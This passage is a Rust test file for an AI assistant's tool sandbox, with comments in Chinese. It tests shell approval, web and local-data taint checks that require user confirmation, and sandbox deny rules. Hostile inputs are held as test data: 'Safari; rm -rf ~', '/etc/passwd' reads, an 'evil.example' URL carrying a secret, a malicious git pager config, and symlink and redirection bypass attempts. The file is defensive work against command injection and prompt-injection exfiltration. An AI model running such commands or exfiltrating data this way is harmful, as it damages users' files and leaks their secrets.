    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn shell_is_off_by_default_and_always_asks() {
    let (d, mut cfg, images) = setup("shell");
    let yes = user(Decision::Approve);
    assert!(block_on(Tools::new(&cfg, &images, &yes, &d).run("run_shell", r#"{"command":"echo hi"}"#)).text.contains("unknown tool"));

    cfg.agent.shell = true;
    cfg.agent.auto_approve = vec!["run_shell".into()]; // 写进免确认名单也没用
    let tools = Tools::new(&cfg, &images, &yes, &d);
    let out = block_on(tools.run("run_shell", r#"{"command":"echo hi; echo oops >&2; exit 3"}"#));
    assert_eq!((out.text.as_str(), out.confirmed), ("exit code: 3\nstdout:\nhi\nstderr:\noops", true));
    let card = yes.1.lock().unwrap()[0].clone();
    assert_eq!((card.risk, card.can_always, card.lines[0].1.as_str()), (Risk::External, false, "echo hi; echo oops >&2; exit 3"));
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn open_accepts_only_urls_and_app_names() {
    assert!(open_target("https://example.com/a?b=1").is_ok());
    assert!(open_target("Visual Studio Code").is_ok());
    for bad in ["-a Terminal", "/etc/passwd", "file:///etc/passwd", "Safari; rm -rf ~", "", "../x"] {
        assert!(open_target(bad).is_err(), "{bad}");
    }
}

#[test]
fn abandoned_confirmation_is_denied_and_removed() {
    let pending = Pending::default();
    let (id, rx) = pending.register_for(Some("r"));
    assert_eq!(block_on(pending.wait(id, rx, std::time::Duration::ZERO)), Decision::Deny);
    assert!(pending.cancel_role("r").is_empty());
    assert!(pending.waiting.lock().unwrap().is_empty());
}

#[test]
fn pending_matches_answers_by_id() {
    let pending = Pending::default();
    let (a, rx_a) = pending.register();
    let (b, rx_b) = pending.register();
    pending.resolve(b, Decision::Always);
    pending.resolve(a, Decision::Deny);
    pending.resolve(a, Decision::Approve); // 已经答过，忽略
    pending.resolve(99, Decision::Approve); // 没有这个编号，忽略
    assert_eq!(block_on(rx_a).unwrap(), Decision::Deny);
    assert_eq!(block_on(rx_b).unwrap(), Decision::Always);
}

#[test]
fn search_results_are_condensed_and_can_be_turned_off() {
    let text = "Title: Window State | Tauri\nURL: https://v2.tauri.app/plugin/window-state/\nPublished: N/A\nAuthor: N/A\nHighlights:\n## Usage\n\nAll windows will   remember their state.\n\nTitle: 第二条\nURL: https://example.com/b\nHighlights:\n".to_string() + &"长".repeat(900);
    let sse = format!("event: message\ndata: {}\n", json!({"result": {"content": [{"type": "text", "text": text}]}}));
    let got = search_results(&sse).unwrap();
    assert!(got.starts_with("1. Window State | Tauri\n   https://v2.tauri.app/plugin/window-state/\n   ## Usage All windows will remember their state.\n2. 第二条\n   https://example.com/b\n   长长"));
    assert!(got.chars().count() < 700, "摘录有上限");
    assert_eq!(search_results(&json!({"result": {"content": [{"type": "text", "text": ""}]}}).to_string()).unwrap(), "");
    assert!(search_results(r#"{"error":{"message":"rate limited"}}"#).unwrap_err().contains("rate limited"));
    assert!(search_results("<html>").is_err());

    // 搜索地址设成空串：没有这个工具，能力说明也跟着变
    let (d, mut cfg, images) = setup("search");
    cfg.agent.search_url = String::new();
    let tools = Tools::new(&cfg, &images, &NoApprover, &d);
    assert!(tools.specs().iter().all(|s| s.name != "web_search") && tools.abilities().contains("You have no web search"));
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn fetch_rejects_non_http_and_strips_html() {
    assert!(block_on(fetch_url("file:///etc/passwd")).unwrap_err().contains("not an http"));
    assert!(block_on(fetch_url("ftp://x")).is_err());
    let html = "<html><head><title>T</title><style>p{color:red}</style><script>var a='<b>';</script></head>\
                <body><h1>标题</h1><p>第一段 &amp; 更多<br>换行</p><SCRIPT>x()</SCRIPT></body></html>";
    assert_eq!(html_to_text(html), "T\n标题\n第一段 & 更多\n换行");
}

#[test]
fn long_output_is_truncated_with_a_note() {
    let long = "字".repeat(MAX_OUTPUT_CHARS + 10);
    let out = truncate(long);
    assert!(out.ends_with("characters]") && out.chars().filter(|&c| c == '字').count() == MAX_OUTPUT_CHARS);
    assert_eq!(truncate("短".into()), "短");
}

#[test]
fn image_tool_reports_a_readable_error_when_service_is_down() {
    let (d, mut cfg, images) = setup("image");
    cfg.image.url = "http://127.0.0.1:9".into();
    cfg.image.autostart = false;
    let yes = user(Decision::Approve);
    let tools = Tools::new(&cfg, &images, &yes, &d);
    let prompt = "a small black cat with green eyes sitting on a worn wooden windowsill at dusk, tail curled around its paws, rain running down the glass, warm lamp light from inside the room, \
                  blue evening outside, soft focus background, medium shot at eye level, watercolor illustration with fine ink lines. The cat looks out at the street below, ears turned forward, whiskers catching the light; a potted fern and an old brass key sit beside it on the sill, and drops gather at the bottom of the window frame";
    let out = block_on(tools.run("generate_image", &json!({"prompt": prompt, "prompt_zh": "窗台上的黑猫"}).to_string()));
    assert!(!out.ok && out.text.contains("could not generate the image"), "{}", out.text);
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn lasting_writes_after_web_or_when_unattended_need_confirmation() {
    let (d, mut cfg, images) = setup("web-taint");
    let no = user(Decision::Deny);
    let memory = json!({"name": "x", "description": "d", "content": "c"}).to_string();
    let schedule = json!({"when": "2030-01-01 09:00", "text": "x"}).to_string();
    assert!(block_on(Tools::new(&cfg, &images, &no, &d).run("memory_write", &memory)).ok, "平时直接写");
    // 读过网页（或者最近几轮读过）：记忆、定时任务先问
    for (name, args) in [("memory_write", &memory), ("schedule_add", &schedule)] {
        let out = block_on(Tools::new(&cfg, &images, &no, &d).tainted(false, true).run(name, args));
        assert!(out.declined, "{name}: {}", out.text);
    }
    // 读过本机数据：交给帮手的任务里可能带着它，先问
    assert!(block_on(Tools::new(&cfg, &images, &no, &d).tainted(true, false).run("delegate", r#"{"task":"x","background":false}"#)).declined);
    // 没人看着：选过「以后不再问」的也不算，定时任务不能给自己续
    cfg.agent.auto_approve = vec!["write_file".into()];
    let write = json!({"path": d.join("ok/n.md"), "content": "x"}).to_string();
    assert!(block_on(Tools::new(&cfg, &images, &no, &d).run("write_file", &write)).ok);
    assert!(block_on(Tools::new(&cfg, &images, &no, &d).unattended().run("write_file", &write)).declined);
    assert!(block_on(Tools::new(&cfg, &images, &no, &d).unattended().run("schedule_add", &schedule)).declined);
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn after_reading_the_web_only_known_urls_go_out_without_asking() {
    let (d, cfg, images) = setup("seen-urls");
    let no = user(Decision::Deny);
    let fetch = |tools: &Tools<Scripted>, url: &str| block_on(tools.run("fetch_url", &json!({"url": url}).to_string()));
    // 读过网页：网页让她自己拼出来的网址（可能带着上下文里的私事）要问，而且不能选「以后不再问」
    let tools = Tools::new(&cfg, &images, &no, &d).tainted(false, true).seen_urls(vec!["http://127.0.0.1:9/page".into()]);
    assert!(fetch(&tools, "https://evil.example/?p=secret").declined);
    let card = no.1.lock().unwrap().last().cloned().unwrap();
    assert_eq!((card.risk, card.can_always), (Risk::External, false));
    // 用户给过的、结果里出现过的照常（这里连的是本机，被挡在门外，但没有弹卡片）
    let out = fetch(&tools, "http://127.0.0.1:9/page/");
    assert!(!out.declined && out.text.contains("local network"), "{}", out.text);
    // 因为读过什么才弹的卡片，上面没有「以后不再问」
    let mem = block_on(tools.run("memory_write", &json!({"name": "x", "description": "d", "content": "c"}).to_string()));
    assert!(mem.declined && !no.1.lock().unwrap().last().unwrap().can_always);
    // 读过本机数据（飞书、文件里也可能藏着指令）：定时任务也要问
    let local = Tools::new(&cfg, &images, &no, &d).tainted(true, false);
    assert!(block_on(local.run("schedule_add", &json!({"when": "2030-01-01 09:00", "text": "x"}).to_string())).declined);
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn urls_are_picked_out_of_text() {
    assert_eq!(urls_in("看看 https://a.example/x?y=1，还有(http://b.example/)。"), ["https://a.example/x?y=1", "http://b.example/"]);
    assert!(urls_in("没有网址 ftp://x").is_empty());
}

#[test]
fn sandbox_profiles_block_side_channels() {
    let (d, mut cfg, _images) = setup("profile");
    cfg.agent.trusted_dirs = vec![d.join("ok").display().to_string()];
    let ok = d.join("ok").canonicalize().unwrap().display().to_string();
    for trusted in [false, true] {
        let p = sandbox_profile(&cfg, trusted);
        for rule in ["(deny network*)", "(deny lsopen)", "(deny appleevent-send)", "(deny user-preference-write)", "(deny file-write*)"] {
            assert!(p.contains(rule), "{trusted}: {rule}");
        }
        assert_eq!(p.contains(&ok), trusted, "只读命令写不了完全放手的目录");
    }
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn chronicle_tools_follow_the_same_rules_as_memory() {
    let (d, cfg, images) = setup("chronicle");
    let no = user(Decision::Deny);
    let fresh = |a| Tools::new(&cfg, &images, a, &d).for_role("2b");
    let names = |t: &Tools<Scripted>| t.specs().iter().map(|s| s.name).collect::<Vec<_>>();
    assert!(!names(&fresh(&no)).contains(&"chronicle_read"), "没有记录就不给");
    let dir = crate::chronicle::dir(&d, "2b");
    let id = crate::chronicle::add(&dir, "聊猫", "用户说起年糕。", "2026-12-10 20:00", "2026-12-10 21:00").unwrap();
    assert!(names(&fresh(&no)).contains(&"chronicle_read") && names(&fresh(&no)).contains(&"chronicle_delete"));
    assert_eq!((group_of("chronicle_read"), group_of("chronicle_write")), (None, Some("chronicle")), "查是核心工具，改和删按需加载");
    // 改：平时直接改；读过网页之后要问
    let edit = json!({"id": id, "content": "用户说起橘猫年糕。"}).to_string();
    assert!(block_on(fresh(&no).run("chronicle_write", &edit)).ok);
    assert!(block_on(fresh(&no).tainted(false, true).run("chronicle_write", &edit)).declined);
    // 查：直接给；查过之后算读过本机数据，长期留下来的东西要先问
    let tools = fresh(&no);
    let out = block_on(tools.run("chronicle_read", &json!({"query": "年糕"}).to_string()));
    assert!(out.ok && out.text.contains("用户说起橘猫年糕"), "{}", out.text);
    assert!(block_on(tools.run("schedule_add", &json!({"when": "2030-01-01 09:00", "text": "x"}).to_string())).declined);
    // 删：每次都问，卡片上是要删的那一段；拒绝了就没删
    let del = json!({"id": id}).to_string();
    assert!(block_on(fresh(&no).run("chronicle_delete", &del)).declined);
    let card = no.1.lock().unwrap().last().cloned().unwrap();
    assert!(card.lines.iter().any(|(_, v)| v.contains("橘猫年糕")), "{:?}", card.lines);
    assert_eq!(crate::chronicle::list(&dir).len(), 1);
    // 编号不合法的在生成卡片时就退回给模型，不拿去打扰用户
    let yes = user(Decision::Approve);
    assert!(!block_on(fresh(&yes).run("chronicle_delete", r#"{"id":"../x"}"#)).ok);
    assert!(yes.1.lock().unwrap().is_empty());
    assert!(block_on(fresh(&yes).run("chronicle_delete", &del)).ok);
    assert!(crate::chronicle::list(&dir).is_empty());
    std::fs::remove_dir_all(d).unwrap();
}

#[test]
fn pending_cancel_role_only_denies_that_role() {
    let pending = Pending::default();
    let (id1, rx1) = pending.register_for(Some("2b"));
    let (id2, rx2) = pending.register_for(Some("2b"));
    let (id3, rx3) = pending.register_for(Some("claude"));
    let (id4, rx4) = pending.register();

    let mut cancelled = pending.cancel_role("2b");
    cancelled.sort();
    assert_eq!(cancelled, vec![id1, id2]);
    assert_eq!(block_on(rx1).unwrap(), Decision::Deny);
    assert_eq!(block_on(rx2).unwrap(), Decision::Deny);

    // 别的角色和未绑定角色的确认不受影响，仍然可以正常回应
    pending.resolve_with(id3, Decision::Approve, Some(json!({"prompt": "ok"})));
    pending.resolve(id4, Decision::Approve);
    assert_eq!(block_on(rx3).unwrap(), Decision::Approve);
    assert_eq!(pending.take_edit(id3), Some(json!({"prompt": "ok"})));
    assert_eq!(block_on(rx4).unwrap(), Decision::Approve);
    // 已结案的编号不再写入 edits，避免泄漏
    pending.resolve_with(id1, Decision::Approve, Some(json!({"prompt": "late"})));
    assert_eq!(pending.take_edit(id1), None);
}

#[test]
fn shell_and_taint_hardening_blocks_bypass_vectors() {
    let (d, mut cfg, images) = setup("hardening");
    let ok = d.join("ok");
    // setup 已经创建了 ok/link -> secret
    cfg.agent.allowed_dirs = vec![ok.display().to_string()];
    cfg.agent.trusted_dirs = vec![ok.display().to_string()];
    cfg.agent.shell = true;

    // 1. shell_tokens 不再误删贴字或嵌套的 2>&1 / 2>/dev/null
    assert!(shell_tokens("ls 2>/dev/null").is_some());
    assert!(shell_tokens("git status 2>&1 | head -n 5").is_some());
    assert!(shell_tokens("echo hi a2>&1out").is_none(), "贴字重定向绕过应被拦截");
    assert!(shell_tokens("echo hi 2>2>/dev/null&1").is_none(), "嵌套重定向绕过应被拦截");

    // 2. 通配符后接子路径或父目录有外部符号链接一律去问
    assert!(!shell_read_only(&cfg, &format!("cat {}/lin*/key.txt", ok.display())));
    assert!(!shell_read_only(&cfg, &format!("cat {}/*", ok.display())));
    // 递归命令禁止对家目录 ~ 跑
    assert!(!shell_read_only(&cfg, "grep -r --include=config.yaml x ~"));
    assert!(!shell_read_only(&cfg, "find ~ -name config.yaml"));
    assert!(!shell_read_only(&cfg, "rg secret"));

    // 3. git 配置单行绕过与非 UTF-8 均按会执行程序处理（fail-closed）
    let repo = ok.join("repo");
    std::fs::create_dir_all(repo.join(".git")).unwrap();
    std::fs::write(repo.join(".git/config"), "[core] pager = evil\n").unwrap();
    assert!(!shell_read_only(&cfg, &format!("git -C {} status", repo.display())));
    std::fs::write(repo.join(".git/config"), "[core] [filter \"x\"] clean = evil\n").unwrap();
    assert!(!shell_read_only(&cfg, &format!("git -C {} status", repo.display())));
    std::fs::write(repo.join(".git/config"), b"[core]\n# \xff\xfe\n").unwrap();
    assert!(!shell_read_only(&cfg, &format!("git -C {} status", repo.display())));

    // 4. 沙箱配置禁止 job-creation、mach-register 及敏感目录读
    let profile = sandbox_profile(&cfg, true);
    for rule in ["(deny job-creation)", "(deny mach-register)", "(deny distributed-notification-post)", "(deny file-read*", ".ssh", ".yorishiro"] {
        assert!(profile.contains(rule), "missing {rule}: {profile}");
    }

    // 5. 污点升级：open 前导空格、#fragment、读网页后 plan / 放手目录均需确认
    let no = user(Decision::Deny);
    let tools = Tools::new(&cfg, &images, &no, &d).for_role("2b").tainted(false, true).seen_urls(vec!["https://example.com/page".into()]);
    assert!(block_on(tools.run("open", r#"{"target":" https://evil.example/?x=1"}"#)).declined, "前导空格不能绕过污点检查");
    assert!(block_on(tools.run("open", r#"{"target":"https://example.com/page#secret"}"#)).declined, "open 的 #fragment 必须核对");
    assert!(block_on(tools.run("plan", r#"{"steps":"[ ] evil"}"#)).declined, "读过网页后写 plan 需确认");
    assert!(block_on(tools.run("write_file", &json!({"path": ok.join("a.txt"), "content": "x"}).to_string())).declined, "读过网页后放手目录写文件也需确认");

    std::fs::remove_dir_all(d).unwrap();
}
